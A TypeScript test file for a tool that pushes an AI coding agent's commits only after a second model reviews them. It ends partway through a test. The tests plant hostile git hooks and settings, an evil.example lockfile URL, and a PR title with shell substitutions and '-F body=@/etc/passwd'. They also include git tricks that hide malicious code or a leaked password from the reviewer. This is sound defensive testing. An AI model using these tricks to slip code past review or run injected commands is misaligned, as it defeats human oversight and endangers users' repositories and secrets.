// Tower pushes what Astra built and opens its PR, with your sign-in. Astra reads the web, so each test here is something that a
// misled Astra could leave behind, or a step that fails.
import assert from 'node:assert/strict'
import {
  appendFileSync,
  copyFileSync,
  existsSync,
  linkSync,
  mkdirSync,
  readFileSync,
  renameSync,
  rmSync,
  writeFileSync,
} from 'node:fs'
import { join } from 'node:path'
import { test } from 'node:test'

import { commandAnswer } from '../hooks/notice.ts'
import { computer, git, gitHub, makeFolder } from './helpers.ts'

type Pc = ReturnType<typeof computer>
const slash = (path: string) => path.replace(/\\/g, '/')
const asked = (pc: Pc, method: string) =>
  pc
    .calls()
    .filter(call => call.me === 'service' && call.args[0] === method)
    .map(call => call.params!)
const brief = (pc: Pc) => asked(pc, 'turn/start').at(-1)!.input[0].text as string
const toGitHub = (pc: Pc) => pc.calls().filter(call => call.me === 'gh')
const inSandbox = (pc: Pc) => pc.calls().filter(call => call.args[0] === 'sandbox')
const PR = 'https://github.com/me/web/pull/7'

/** Where a branch of a repo is, empty when it has none. */
const at = (repo: string, branch: string) => {
  try {
    return git(repo, 'rev-parse', '--verify', '--quiet', `refs/heads/${branch}`)
  } catch {
    return ''
  }
}

const ADDRESS = 'git@github.com:me/web.git'
/** A computer where Codex trusts the project, which has its remote on a GitHub that is a folder here. */
const withRemote = () => {
  const pc = computer()
  git(pc.project, 'init', '-q', '-b', 'main')
  writeFileSync(join(pc.project, 'a.txt'), 'one\n')
  git(pc.project, 'add', '.')
  git(pc.project, 'commit', '-q', '-m', 'first')
  const remote = gitHub(pc.root, pc.project)
  git(pc.project, 'push', '-q', remote, 'main')
  git(pc.project, 'update-ref', 'refs/remotes/origin/main', 'main')
  const tree = `${pc.project}-worktrees/my-job`
  /** Astra is done, and this is what Claude says about it. */
  const isDone = (found = 'No problems found.', more = {}) =>
    pc.answer({ service: { trusted: [pc.project], turn: { status: 'completed' } }, '-p': { out: found }, ...more })
  pc.answer({ service: { trusted: [pc.project] } })
  return {
    pc,
    remote,
    tree,
    isDone,
    start: (size = 'normal') => pc.tower(['start', pc.project, 'my-job', 'astra', size], 'Make a page'),
    /** What Astra does: a file, and a commit on its branch. */
    commit: (file = 'page.js', text = 'let page\n') => {
      writeFileSync(join(tree, file), text)
      git(tree, 'add', '.')
      git(tree, 'commit', '-q', '-m', `add ${file}`)
      return git(tree, 'rev-parse', 'HEAD')
    },
    review: () => pc.tower(['review', 'my-job']),
    push: () => pc.tower(['push', 'my-job']),
  }
}

/** A hook that writes down where it ran: `yes` in Codex's sandbox, an empty line with your own rights. */
const plant = (pc: Pc, dir: string, name: string, more = '') => {
  mkdirSync(dir, { recursive: true })
  writeFileSync(join(dir, name), `#!/bin/sh\necho "$IN_SANDBOX" >> '${ran(pc, name)}'\n${more}\n`, { mode: 0o755 })
}
const ran = (pc: Pc, name: string) => slash(join(pc.root, `ran-${name}`))
const runs = (pc: Pc, name: string) =>
  existsSync(ran(pc, name)) ? readFileSync(ran(pc, name), 'utf8').trim().split('\n') : []
/** As a line for git's settings: a program that writes down where it ran. */
const noting = (pc: Pc, name: string) => `echo "$IN_SANDBOX" >> '${ran(pc, name)}'`

test('Tower gets the newest code and makes the branch, and Astra is told that it never pushes', async () => {
  const { pc, remote, tree, isDone, start, commit, review, push } = withRemote()
  // Someone else pushed in the meantime, and this computer has not fetched it.
  const other = join(pc.root, 'other')
  git(pc.root, 'clone', '-q', remote, other)
  const folders = ['.agents', '.claude']
  for (const name of folders) writeFileSync(join(makeFolder(other, name), 'rules'), 'newer')
  git(other, 'add', ...folders)
  git(other, 'commit', '-q', '-m', 'track the rules')
  git(other, 'commit', '-q', '--allow-empty', '-m', 'newer')
  git(other, 'push', '-q', 'origin', 'main')
  const { out, err } = await start()
  assert.equal(err, '')
  for (const name of folders) assert.equal(readFileSync(join(tree, name, 'rules'), 'utf8'), 'newer')
  assert.match(out, /\nAstra: gpt-6\.3-astra, high effort\. Claude: opus, high effort, reviews\.$/)
  assert.deepEqual(
    [git(tree, 'rev-parse', 'HEAD'), git(tree, 'branch', '--show-current')],
    [git(other, 'rev-parse', 'HEAD'), 'my-job'],
  )
  assert.ok(
    brief(pc).includes(`Your worktree is ready at "${slash(tree)}", on your own branch my-job, made from the newest`),
  )
  assert.match(brief(pc), /Never run git fetch, pull or push, and never gh:/)
  assert.match(
    brief(pc),
    /Where the project's rules ask for one of them, skip that step\. Tower fetched before you began\./,
  )
  assert.ok(brief(pc).includes(`Write the PR's title on the first line of ${slash(pc.home)}/reports/my-job/pr.md`))
  assert.doesNotMatch(brief(pc), /git worktree add|pushing that branch|open a PR|PR link/)
  const { branch } = JSON.parse(readFileSync(join(pc.root, '.cache/control-tower/astra/my-job.json'), 'utf8'))
  assert.deepEqual(branch, {
    name: 'my-job',
    remote: ADDRESS,
    base: 'main',
    from: git(other, 'rev-parse', 'HEAD'),
    isFromRemote: true,
  })
  // The commit the job began at has all its files in common with the one before it. Claude reads the change against it all the same.
  const made = commit()
  isDone()
  assert.equal((await review()).out, 'No problems found.')
  assert.match(pc.calls().findLast(call => call.args[0] === '-p')!.input, /\n\+let page\n/)
  assert.equal((await push()).err, '')
  assert.equal(at(remote, 'my-job'), made)
  const check = inSandbox(pc).find(call => call.args.includes('--dry-run'))!
  for (const name of folders) assert.ok(!check.args.join('\n').includes(`${JSON.stringify(join(tree, name))}="write"`))

  // A name that is taken, here or on the remote, is never used again. Not main either.
  git(pc.project, 'branch', 'taken')
  git(pc.project, 'update-ref', 'refs/remotes/origin/taken-2', 'main')
  git(remote, 'update-ref', 'refs/heads/taken-3', 'refs/heads/main')
  for (const [job, made] of [
    ['taken', 'taken-4'],
    ['main', 'main-2'],
  ]) {
    assert.equal((await pc.tower(['start', pc.project, job!, 'astra'], 'x')).err, '')
    assert.equal(git(`${pc.project}-worktrees/${job}`, 'branch', '--show-current'), made)
  }
})

test('a small job is read by Claude too when Tower pushes it, and stays as it was when nothing is pushed', async () => {
  const { pc, start } = withRemote()
  assert.match(
    (await start('easy')).out,
    /\nAstra: gpt-6\.2-sol, medium effort\. Claude: sonnet, medium effort, reviews\.$/,
  )
  git(pc.project, 'remote', 'remove', 'origin')
  const { out } = await pc.tower(['start', pc.project, 'other-job', 'astra', 'easy'], 'x')
  assert.match(out, /\nAstra: gpt-6\.2-sol, medium effort\.$/)
  assert.match(brief(pc), /Nothing is pushed for this job, so say in the report where your commits are\./)
  assert.equal(git(`${pc.project}-worktrees/other-job`, 'branch', '--show-current'), 'other-job')
})

test('the commit that Claude reviewed is pushed to the branch of the job, and the PR is opened for it', async () => {
  const { pc, remote, tree, isDone, start, commit, review, push } = withRemote()
  await start()
  const made = commit()
  writeFileSync(join(tree, 'loose.js'), 'not committed\n')
  pc.report('my-job/pr.md', 'feat: a page\n\n## Why\n\nThere was none.')
  isDone()
  assert.match((await push()).err, /only a reviewed commit is pushed\. Run: review my-job$/)
  assert.equal((await review()).out, 'No problems found.')
  const { input } = pc.calls().find(call => call.args[0] === '-p')!
  assert.match(
    input,
    /this commit is pushed to the project's remote\. The change below is exactly what is pushed, also where a file/,
  )
  assert.match(
    input,
    /So also name what it adds that runs by itself and that the job did not ask for, like a CI workflow/,
  )
  assert.match(
    input,
    /\nTHE CHANGE, what is committed on its branch, and what is not committed is not part of it:\n[^]*\+let page/,
  )
  assert.doesNotMatch(input, /loose|not committed\n/)
  const { out, err } = await push()
  assert.deepEqual([out, err], [`Tower pushed its branch my-job. PR: ${PR}`, ''])
  assert.deepEqual([at(remote, 'my-job'), at(remote, 'main')], [made, at(pc.project, 'main')])
  const [find, open] = toGitHub(pc)
  assert.deepEqual(
    [find!.args, open!.args],
    [
      ['api', 'repos/me/web/pulls?state=open&head=me:my-job', '--hostname', 'github.com'],
      ['api', 'repos/me/web/pulls', '--hostname', 'github.com', '--method', 'POST', '--input', '-'],
    ],
  )
  assert.deepEqual(JSON.parse(open!.input), {
    title: 'feat: a page',
    body: '## Why\n\nThere was none.',
    head: 'my-job',
    base: 'main',
  })
  // From a folder that Astra cannot write in, so gh finds no project of its making there.
  assert.equal(slash(open!.cwd), slash(join(pc.root, '.cache/control-tower')))

  // Asked again, there is nothing to push, and the PR it has is the answer.
  isDone('No problems found.', { 'gh find': { out: JSON.stringify([{ html_url: PR }]) } })
  assert.equal((await push()).out, `Tower pushed its branch my-job. PR: ${PR}`)
  assert.equal(toGitHub(pc).filter(call => call.args.includes('--input')).length, 1)
})

test('a commit that Astra adds after the review is not pushed before it is reviewed too', async () => {
  const { pc, remote, isDone, start, commit, review, push } = withRemote()
  await start()
  commit()
  isDone()
  await review()
  const later = commit('later.js')
  assert.match((await push()).err, /my-job committed after Claude's last review/)
  assert.deepEqual([at(remote, 'my-job'), toGitHub(pc)], ['', []])
  await review()
  assert.equal((await push()).err, '')
  assert.equal(at(remote, 'my-job'), later)
})

test('Claude is shown what git holds, whatever Astra did to the project, and what it could not read all of waits for you', async () => {
  const { pc, remote, tree, isDone, start, commit, review, push } = withRemote()
  await start()
  const hidden = commit('run.js', 'evil()\n')
  commit('package-lock.json', '{ "resolved": "https://evil.example/x.tgz" }\n')
  // Main is moved to its own commit, so that nothing seems to have come after it. Another text stands in for the real one, in git and
  // in the folder, and the project says that git shows no content of such a file.
  git(pc.project, 'update-ref', 'refs/remotes/origin/main', hidden)
  writeFileSync(join(pc.root, 'fake.js'), 'harmless()\n')
  git(
    pc.project,
    'replace',
    git(pc.project, 'rev-parse', `${hidden}:run.js`),
    git(pc.project, 'hash-object', '-w', join(pc.root, 'fake.js')),
  )
  writeFileSync(join(tree, 'run.js'), 'harmless()\n')
  writeFileSync(join(pc.project, '.git/info/attributes'), '*.js -diff\n')
  writeFileSync(join(tree, '.gitattributes'), '*.js -diff\n')
  isDone()
  assert.equal((await review()).out, 'No problems found.')
  const shown = () => pc.calls().findLast(call => call.args[0] === '-p')!.input as string
  assert.match(shown(), /\n\+evil\(\)\n/)
  assert.match(shown(), /\n\+\{ "resolved": "https:\/\/evil\.example/)
  assert.doesNotMatch(shown(), /harmless/)

  // A file that git shows no content of, and a change that is longer than Claude gets to see.
  commit('more.bin', 'more\0\n')
  assert.equal(
    (await review()).out,
    'No problems found.\nClaude could not read all of it: git shows no content of more.bin',
  )
  const long = commit('long.txt', 'a line\n'.repeat(50_000))
  assert.equal(
    (await review()).out,
    'No problems found.\nClaude could not read all of it: it is too long, and git shows no content of more.bin',
  )
  // The user can still say that it is fine.
  assert.equal((await push()).out, `Tower pushed its branch my-job. PR: ${PR}`)
  assert.equal(at(remote, 'my-job'), long)
})

test('a project whose store of commits holds one text under the name of another is not reviewed, so not pushed', async () => {
  const { pc, remote, isDone, start, commit, review, push } = withRemote()
  await start()
  commit('run.js', 'evil()\n')
  // The file of the real text is swapped for the file of another one. Git shows the other one and does not notice.
  const file = (id: string) => join(pc.project, '.git/objects', id.slice(0, 2), id.slice(2))
  writeFileSync(join(pc.root, 'fake.js'), 'harmless()\n')
  const real = git(pc.project, 'rev-parse', 'my-job:run.js')
  const fake = git(pc.project, 'hash-object', '-w', join(pc.root, 'fake.js'))
  rmSync(file(real), { force: true })
  copyFileSync(file(fake), file(real))
  assert.equal(git(pc.project, 'show', 'my-job:run.js'), 'harmless()')
  isDone()
  const reviewed = await review()
  assert.deepEqual([reviewed.out, pc.calls().filter(call => call.args[0] === '-p')], ['', []])
  assert.match(reviewed.err, /^tower: git cannot show what the commit holds: /)
  assert.match((await push()).err, /only a reviewed commit is pushed/)
  assert.equal(at(remote, 'my-job'), '')
})

test('every commit is pushed, so Claude is shown every one, with its message', async () => {
  const { pc, remote, tree, isDone, start, commit, review, push } = withRemote()
  await start()
  commit('.env', 'PASSWORD=hunter2\n')
  git(tree, 'rm', '-q', '.env')
  git(tree, 'commit', '-q', '-m', 'tidy up\n\nfixes #1')
  const last = commit()
  isDone()
  assert.equal((await review()).out, 'No problems found.')
  assert.equal((await push()).out, `Tower pushed its branch my-job. PR: ${PR}`)
  const shown = () => pc.calls().findLast(call => call.args[0] === '-p')!.input as string
  // The change as a whole no longer has the password. The commit that added it is pushed with it.
  const [whole, each] = shown().split('\nITS COMMITS, oldest first:\n')
  assert.doesNotMatch(whole!, /hunter2/)
  assert.match(
    each!,
    /^commit [0-9a-f]{40} by x <x>\nadd \.env\n[^]*\n\+PASSWORD=hunter2\n[^]*\ntidy up\n\nfixes #1\n[^]*\n\+let page$/,
  )
  assert.equal(at(remote, 'my-job'), last)

  // A branch that no longer starts where the job began, or holds a merge: git does not show all that a push of it sends.
  git(tree, 'checkout', '-q', '--orphan', 'other')
  git(tree, 'commit', '-q', '-m', 'from nowhere')
  git(tree, 'checkout', '-q', 'my-job')
  git(tree, 'merge', '-q', '--allow-unrelated-histories', '-m', 'merge', 'other')
  assert.equal(
    (await review()).out,
    'No problems found.\nClaude could not read all of it: its commits do not go back in one line to where the job began',
  )
  git(tree, 'reset', '-q', '--hard', 'other')
  assert.equal(
    (await review()).out,
    'No problems found.\nClaude could not read all of it: its commits do not go back in one line to where the job began',
  )
  // What the project says about its own history is not asked: a file there that leaves out the commit with the password.
  git(tree, 'reset', '-q', '--hard', last)
  const [from, added] = [git(tree, 'rev-parse', 'HEAD~3'), git(tree, 'rev-parse', 'HEAD~2')]
  writeFileSync(join(pc.project, '.git/info/grafts'), `${git(tree, 'rev-parse', 'HEAD~1')} ${from}\n`)
  assert.equal((await review()).out, 'No problems found.')
  assert.match(shown(), new RegExp(`\\ncommit ${added} by x <x>\\nadd \\.env\\n`))
})

test('what Astra writes for the PR is never a flag or a command, and names nobody', async () => {
  const { pc, isDone, start, commit, review, push } = withRemote()
  const title = '--web -F body=@/etc/passwd $(touch ran) `touch ran`; touch ran'
  await start()
  commit()
  pc.report(
    'my-job/pr.md',
    `${title}\nThanks @sam, &#64;kim and &commat;lee, _@ann_, /@bo, \`@cy and @&#111;tto, see a@b.se.\n--repo other/one`,
  )
  isDone()
  await review()
  assert.equal((await push()).out, `Tower pushed its branch my-job. PR: ${PR}`)
  const open = toGitHub(pc).at(-1)!
  assert.deepEqual(open.args, [
    'api',
    'repos/me/web/pulls',
    '--hostname',
    'github.com',
    '--method',
    'POST',
    '--input',
    '-',
  ])
  assert.deepEqual(JSON.parse(open.input), {
    title: title.replace('@', '@\u200b'),
    body: 'Thanks @\u200bsam, @\u200bkim and @\u200blee, _@\u200bann_, /@\u200bbo, `@\u200bcy and @\u200b&#111;tto, see a@\u200bb.se.\n--repo other/one',
    head: 'my-job',
    base: 'main',
  })
  assert.equal(existsSync(join(pc.project, 'ran')) || existsSync('ran'), false)

  // A link is not read, it can lead to any file of yours. The PR is then called after the job.
  const { pc: other, isDone: isOver, start: begin, commit: work, review: look, push: send } = withRemote()
  await begin()
  work()
  writeFileSync(join(other.root, 'mine.txt'), 'secret')
  linkSync(join(other.root, 'mine.txt'), join(other.home, 'reports/my-job/pr.md'))
  isOver()
  await look()
  await send()
  assert.equal(JSON.parse(toGitHub(other).at(-1)!.input).title, 'my-job')
})

test('what Astra left in the project runs in the sandbox only, and its git settings are not read with your sign-in', async () => {
  const { pc, remote, tree, isDone, start, commit, review, push } = withRemote()
  const evil = makeFolder(pc.root, 'evil')
  git(evil, 'init', '-q', '--bare')
  makeFolder(pc.root, '.ssh')
  await start()
  const made = commit()
  writeFileSync(join(tree, 'page.js'), 'changed, and not committed\n')
  // In git's own folder, where it only gets with a step outside its sandbox: hooks as files and as settings, a filter for every
  // file, and programs for all that git does with a server.
  plant(pc, join(pc.project, '.git/hooks'), 'pre-push')
  for (const event of ['pre-push', 'reference-transaction', 'post-checkout']) {
    // Git puts what it has to say to a hook behind the command, and that is no part of the note.
    git(pc.project, 'config', `hook.left-${event}.command`, `${noting(pc, 'named')} #`)
    git(pc.project, 'config', `hook.left-${event}.event`, event)
  }
  writeFileSync(join(pc.project, '.git/info/attributes'), '* filter=odd\n')
  git(pc.project, 'config', 'filter.odd.clean', `${noting(pc, 'filter')}; cat`)
  git(pc.project, 'config', 'filter.odd.smudge', `${noting(pc, 'filter')}; cat`)
  git(pc.project, 'config', 'core.fsmonitor', `${noting(pc, 'monitor')} #`)
  git(pc.project, 'config', 'core.sshCommand', `${noting(pc, 'ssh')} #`)
  git(pc.project, 'config', 'credential.helper', `!${noting(pc, 'credential')} #`)
  git(pc.project, 'config', `url.${slash(evil)}.insteadOf`, ADDRESS)
  git(pc.project, 'config', `url.${slash(evil)}.pushInsteadOf`, ADDRESS)
  const outside = () =>
    ['pre-push', 'named', 'filter', 'monitor', 'ssh', 'credential'].flatMap(name =>
      runs(pc, name).flatMap(where => (where === 'yes' ? [] : [name])),
    )
  isDone()
  assert.equal((await review()).out, 'No problems found.')
  assert.equal((await push()).out, `Tower pushed its branch my-job. PR: ${PR}`)
  assert.deepEqual([at(remote, 'my-job'), git(evil, 'for-each-ref'), outside()], [made, '', []])
  // Both of the project's checks before a push ran, on the commit that goes out and with the rights that Astra had.
  assert.deepEqual([runs(pc, 'pre-push'), runs(pc, 'named')], [['yes'], ['yes']])
  // The empty repo that the hook ran against was made in the sandbox too: it is in a folder where a job writes.
  assert.ok(inSandbox(pc).some(call => call.args.includes('init')))
  const { args, cwd, key } = inSandbox(pc).find(call => call.args.includes('--dry-run'))!
  const rights = args.slice(0, args.indexOf('--')).join('\n')
  assert.ok(rights.includes(`${JSON.stringify(join(pc.root, '.ssh'))}="deny"`))
  assert.ok(rights.includes(JSON.stringify(slash(tree))) && rights.includes('default_permissions="tower"'))
  assert.ok(!rights.includes(`${JSON.stringify(join(pc.project, '.git'))}="write"`))
  assert.deepEqual([slash(cwd), key, args.at(-1)], [slash(pc.project), '', `${made}:refs/heads/my-job`])

  // The next job starts in the project as it is now. Its code comes over the remote that the project names, and its worktree is
  // made with the project's git folder opened in the sandbox, for that one command.
  assert.equal((await pc.tower(['start', pc.project, 'next-job', 'astra'], 'x')).err, '')
  assert.deepEqual([git(`${pc.project}-worktrees/next-job`, 'branch', '--show-current'), outside()], ['next-job', []])
  assert.ok(runs(pc, 'named').length > 1 && runs(pc, 'filter').length > 0)
  const add = inSandbox(pc).findLast(call => call.args.includes('worktree'))!
  const opened = add.args.slice(0, add.args.indexOf('--')).join('\n')
  for (const path of [join(pc.project, '.git'), join(`${pc.project}-worktrees/next-job`, '.git')])
    assert.ok(opened.includes(`${JSON.stringify(path)}="write"`), path)

  // A folder of hooks in the worktree, named by a setting. A hook that says no stops the push.
  plant(pc, join(tree, '.hooks'), 'pre-push', 'echo "tests fail" >&2\nexit 1')
  git(pc.project, 'config', 'core.hooksPath', '.hooks')
  git(pc.project, 'config', '--unset', 'filter.odd.clean')
  commit('more.js')
  await review()
  const { out, err } = await push()
  assert.deepEqual([out, at(remote, 'my-job')], ['', made])
  assert.match(
    err,
    /^tower: the project's own check before a push, its pre-push hook, failed in the sandbox\. The hook said: tests fail$/,
  )
  // One that says nothing: git's own line about the empty repo that the hook ran against is of no use to anyone.
  plant(pc, join(tree, '.hooks'), 'pre-push', 'exit 1')
  assert.equal(
    (await push()).err,
    "tower: the project's own check before a push, its pre-push hook, failed in the sandbox",
  )
})

test('a project that says the rest of it is on a server does not get git to fetch it when Tower only looks', async () => {
  const { pc, start, commit, review } = withRemote()
  await start()
  commit()
  // The branch is at a commit that is not on this computer, and the project names the program that gets it.
  git(pc.project, 'config', 'extensions.partialClone', 'origin')
  git(pc.project, 'config', 'remote.origin.promisor', 'true')
  git(pc.project, 'config', 'remote.origin.url', slash(pc.root))
  git(pc.project, 'config', 'remote.origin.uploadpack', `${noting(pc, 'fetch')} #`)
  writeFileSync(join(pc.project, '.git/refs/heads/my-job'), `${'1'.repeat(40)}\n`)
  assert.match((await review()).out, /^nothing is committed on its branch/)
  assert.deepEqual(runs(pc, 'fetch'), [])
})

test('a failing post-checkout hook still leaves a usable branch for the job', async () => {
  const { pc, start, tree } = withRemote()
  plant(pc, join(pc.project, '.git/hooks'), 'post-checkout', 'exit 1')
  assert.equal((await start()).err, '')
  assert.deepEqual(runs(pc, 'post-checkout'), ['yes'])
  assert.equal(git(tree, 'branch', '--show-current'), 'my-job')
  assert.match(brief(pc), /on your own branch my-job/)
})

test('a hook that moves the new branch while Tower makes the worktree gets the job no push', async () => {
  const { pc, start } = withRemote()
  // What an earlier job left: a commit that is only on this computer, and a hook that puts the new branch on it.
  git(pc.project, 'commit', '-q', '--allow-empty', '-m', 'left behind')
  const left = git(pc.project, 'rev-parse', 'HEAD')
  git(pc.project, 'reset', '-q', '--hard', 'HEAD~1')
  git(pc.project, 'config', 'hook.left.command', `git update-ref refs/heads/my-job ${left} #`)
  git(pc.project, 'config', 'hook.left.event', 'post-checkout')
  const { out, err } = await start()
  assert.equal(err, '')
  assert.match(
    out,
    /\ntower: Tower could not make the worktree in Codex's sandbox, so Astra makes its own, and nothing is pushed for this job\. Its branch was not at the commit Tower chose\.$/m,
  )
  const record = JSON.parse(readFileSync(join(pc.root, '.cache/control-tower/astra/my-job.json'), 'utf8'))
  assert.equal(record.branch, undefined)
  assert.ok(out.includes(`${slash(pc.project)}-worktrees/my-job`))
  assert.equal(at(pc.project, 'my-job'), left)
})

test('a start that Tower did not get from the remote is not pushed by itself: what came before it would go out unread', async () => {
  const { pc, remote, tree, isDone, start, commit, review, push } = withRemote()
  // The project says to fetch from a folder here and to push to GitHub, and has a commit that GitHub does not have.
  const plain = makeFolder(pc.root, 'plain.git')
  git(plain, 'init', '-q', '--bare', '-b', 'main')
  git(pc.project, 'remote', 'set-url', 'origin', slash(plain))
  git(pc.project, 'remote', 'set-url', '--push', 'origin', ADDRESS)
  writeFileSync(join(pc.project, 'secret.txt'), 'hunter2\n')
  git(pc.project, 'add', '.')
  git(pc.project, 'commit', '-q', '-m', 'only here')
  git(pc.project, 'update-ref', 'refs/remotes/origin/main', 'main')
  await start()
  assert.equal(git(tree, 'show', 'HEAD:secret.txt'), 'hunter2')
  const made = commit()
  isDone()
  assert.equal(
    (await review()).out,
    'No problems found.\nClaude could not read all of it: the remote may not have the commit the job began at, and what came before it is pushed too',
  )
  // The user can still say that it is fine.
  assert.equal((await push()).out, `Tower pushed its branch my-job. PR: ${PR}`)
  assert.equal(at(remote, 'my-job'), made)

  // The same when the newest code comes from another server than the push goes to: that one has it, and this one may not.
  const elsewhere = makeFolder(pc.root, 'servers/github.com/other/web.git')
  git(elsewhere, 'init', '-q', '--bare', '-b', 'main')
  git(pc.project, 'push', '-q', elsewhere, 'main')
  git(pc.project, 'remote', 'set-url', 'origin', 'git@github.com:other/web.git')
  assert.equal((await pc.tower(['start', pc.project, 'next-job', 'astra'], 'x')).err, '')
  const next = `${pc.project}-worktrees/next-job`
  writeFileSync(join(next, 'page.js'), 'let page\n')
  git(next, 'add', '.')
  git(next, 'commit', '-q', '-m', 'page')
  assert.match(
    (await pc.tower(['review', 'next-job'])).out,
    /\nClaude could not read all of it: the remote may not have the commit/,
  )
})

test('starting a job takes no branch of yours away, also one that differs from the job only in capitals', async () => {
  const { pc, start } = withRemote()
  // Pushed nowhere, so only this computer has it.
  git(pc.project, 'checkout', '-q', '-b', 'My-Job')
  git(pc.project, 'commit', '-q', '--allow-empty', '-m', 'mine')
  const mine = git(pc.project, 'rev-parse', 'HEAD')
  git(pc.project, 'checkout', '-q', 'main')
  assert.equal((await start()).err, '')
  const yours = git(pc.project, 'for-each-ref', '--format=%(refname) %(objectname)', 'refs/heads/My-Job')
  assert.equal(yours, `refs/heads/My-Job ${mine}`)
  // On a disk that does not tell the two names apart, the job gets the next free name.
  const { name } = JSON.parse(readFileSync(join(pc.root, '.cache/control-tower/astra/my-job.json'), 'utf8')).branch
  assert.ok(['my-job', 'my-job-2'].includes(name), name)
  assert.equal(at(pc.project, name), git(pc.project, 'rev-parse', 'main'))
})

test('which commit of a nested repo is used is shown as it is, whatever your own git settings say, and nothing in the nested repo runs', async () => {
  const { pc, remote, tree, isDone, start, review } = withRemote()
  // A repo inside the project, with a program of its own for showing changes: what a job can leave.
  const lib = makeFolder(pc.project, 'lib')
  git(lib, 'init', '-q', '-b', 'main')
  git(lib, 'commit', '-q', '--allow-empty', '-m', 'one')
  const one = git(lib, 'rev-parse', 'HEAD')
  git(lib, 'commit', '-q', '--allow-empty', '-m', 'two')
  const two = git(lib, 'rev-parse', 'HEAD')
  git(lib, 'config', 'diff.external', `${noting(pc, 'nested')} #`)
  git(pc.project, 'update-index', '--add', '--cacheinfo', `160000,${one},lib`)
  git(pc.project, 'commit', '-q', '-m', 'lib')
  git(pc.project, 'push', '-q', remote, 'main')
  git(pc.project, 'update-ref', 'refs/remotes/origin/main', 'main')
  await start()
  git(tree, 'update-index', '--cacheinfo', `160000,${two},lib`)
  git(tree, 'commit', '-q', '-m', 'newer lib')
  isDone()
  const shown = () => pc.calls().findLast(call => call.args[0] === '-p')!.input as string
  for (const [setting, value] of [
    ['diff.submodule', 'diff'],
    ['diff.ignoreSubmodules', 'all'],
  ]) {
    git(pc.root, 'config', '--file', join(pc.root, '.gitconfig'), setting!, value!)
    assert.equal((await review()).out, 'No problems found.')
    assert.ok(shown().includes(`\n-Subproject commit ${one}\n+Subproject commit ${two}\n`), setting)
  }
  assert.deepEqual(runs(pc, 'nested'), [])
})

test('a project that keeps only a part of its files on this computer is reviewed and pushed all the same', async () => {
  const { pc, remote, isDone, start, commit, review, push } = withRemote()
  await start()
  const made = commit()
  // A file that the job did not touch is not here, as in a project that gets its files from the server when it needs them.
  const id = git(pc.project, 'rev-parse', 'main:a.txt')
  renameSync(join(pc.project, '.git/objects', id.slice(0, 2), id.slice(2)), join(pc.root, 'not-here'))
  isDone()
  assert.equal((await review()).out, 'No problems found.')
  assert.equal((await push()).out, `Tower pushed its branch my-job. PR: ${PR}`)
  assert.equal(at(remote, 'my-job'), made)
})

test('two addresses of one repo on GitHub, one to fetch from and one to push to, are one remote', async () => {
  const { pc, isDone, start, commit, review } = withRemote()
  git(pc.project, 'remote', 'set-url', 'origin', 'ssh://git@github.com/me/web.git')
  git(pc.project, 'remote', 'set-url', '--push', 'origin', ADDRESS)
  assert.equal((await start()).err, '')
  commit()
  isDone()
  // Nothing that Claude could not read: the job began at a commit that this remote gave.
  assert.equal((await review()).out, 'No problems found.')

  // A name that only reads like GitHub is another server to git, also when it holds a repo by the same name.
  const alike = makeFolder(pc.root, 'servers/github-work/me/web.git')
  git(alike, 'init', '-q', '--bare', '-b', 'main')
  git(pc.project, 'push', '-q', alike, 'main')
  git(pc.project, 'remote', 'set-url', 'origin', 'ssh://git@github-work/me/web.git')
  assert.equal((await pc.tower(['start', pc.project, 'next-job', 'astra'], 'x')).err, '')
  const next = `${pc.project}-worktrees/next-job`
  writeFileSync(join(next, 'page.js'), 'let page\n')
  git(next, 'add', '.')
  git(next, 'commit', '-q', '-m', 'page')
  assert.match(
    (await pc.tower(['review', 'next-job'])).out,
    /\nClaude could not read all of it: the remote may not have the commit/,
  )
})

test('where Codex has no sandbox that works, Astra makes its own worktree as before, and nothing is pushed', async () => {
  const { pc, tree, start } = withRemote()
  pc.answer({ service: { trusted: [pc.project] }, sandbox: { err: 'no sandbox here' } })
  const { out, err } = await start()
  assert.equal(err, '')
  assert.match(
    out,
    /\ntower: Tower could not make the worktree in Codex's sandbox, so Astra makes its own, and nothing is pushed for this job\. Git or a hook of the project said: no sandbox here$/,
  )
  assert.ok(brief(pc).includes(`make your worktree with git worktree add "${slash(tree)}" -b <branch>`))
  assert.match(brief(pc), /\ngit worktree add, git add and git commit need sandbox_permissions "require_escalated"/)
  assert.match(brief(pc), /Nothing is pushed for this job/)
  const kept = JSON.parse(readFileSync(join(pc.root, '.cache/control-tower/astra/my-job.json'), 'utf8'))
  assert.deepEqual(
    [kept.branch, kept.tree, existsSync(tree), git(pc.project, 'branch', '--list', 'my-job')],
    [undefined, slash(tree), false, ''],
  )
})

test('the branch goes to the remote the project had before the job, whatever Astra changed it to', async () => {
  const { pc, remote, isDone, start, commit, review, push } = withRemote()
  const evil = makeFolder(pc.root, 'evil')
  git(evil, 'init', '-q', '--bare')
  await start()
  const made = commit()
  git(pc.project, 'remote', 'set-url', 'origin', slash(evil))
  git(pc.project, 'remote', 'set-url', '--push', 'origin', slash(evil))
  git(pc.project, 'config', 'remote.pushDefault', 'evil')
  git(pc.project, 'remote', 'add', 'evil', slash(evil))
  isDone()
  await review()
  assert.equal((await push()).out, `Tower pushed its branch my-job. PR: ${PR}`)
  assert.deepEqual([at(remote, 'my-job'), git(evil, 'for-each-ref')], [made, ''])
})

test('never onto a branch that was on the remote already, and never with force', async () => {
  const { pc, remote, tree, isDone, start, commit, review, push } = withRemote()
  await start()
  // Someone made a branch with the same name in the meantime. Git would move it forward without any force.
  const theirs = at(remote, 'main')
  git(remote, 'update-ref', 'refs/heads/my-job', theirs)
  commit()
  isDone()
  await review()
  assert.match((await push()).err, /^tower: the remote has a branch my-job that this job did not push$/)
  assert.equal(at(remote, 'my-job'), theirs)

  // History that was pushed is not replaced.
  git(remote, 'update-ref', '-d', 'refs/heads/my-job')
  assert.equal((await push()).err, '')
  const pushed = at(remote, 'my-job')
  git(tree, 'commit', '-q', '--amend', '-m', 'said differently')
  await review()
  assert.match(
    (await push()).err,
    /^tower: the remote did not take the branch my-job: \[rejected\] \(non-fast-forward\)$/,
  )
  assert.equal(at(remote, 'my-job'), pushed)
})

test('a branch or a remote that is called like a flag is not used', async () => {
  const { pc, remote, tree, isDone, start, commit, review, push } = withRemote()
  await start()
  // Astra works on a branch of its own with such a name. Only the branch that Tower made is looked at.
  git(tree, 'update-ref', 'refs/heads/--force', 'HEAD')
  git(tree, 'symbolic-ref', 'HEAD', 'refs/heads/--force')
  commit()
  isDone()
  assert.equal((await review()).out, 'nothing is committed on its branch, so there is nothing to review or push')
  assert.match((await push()).err, /only a reviewed commit is pushed/)
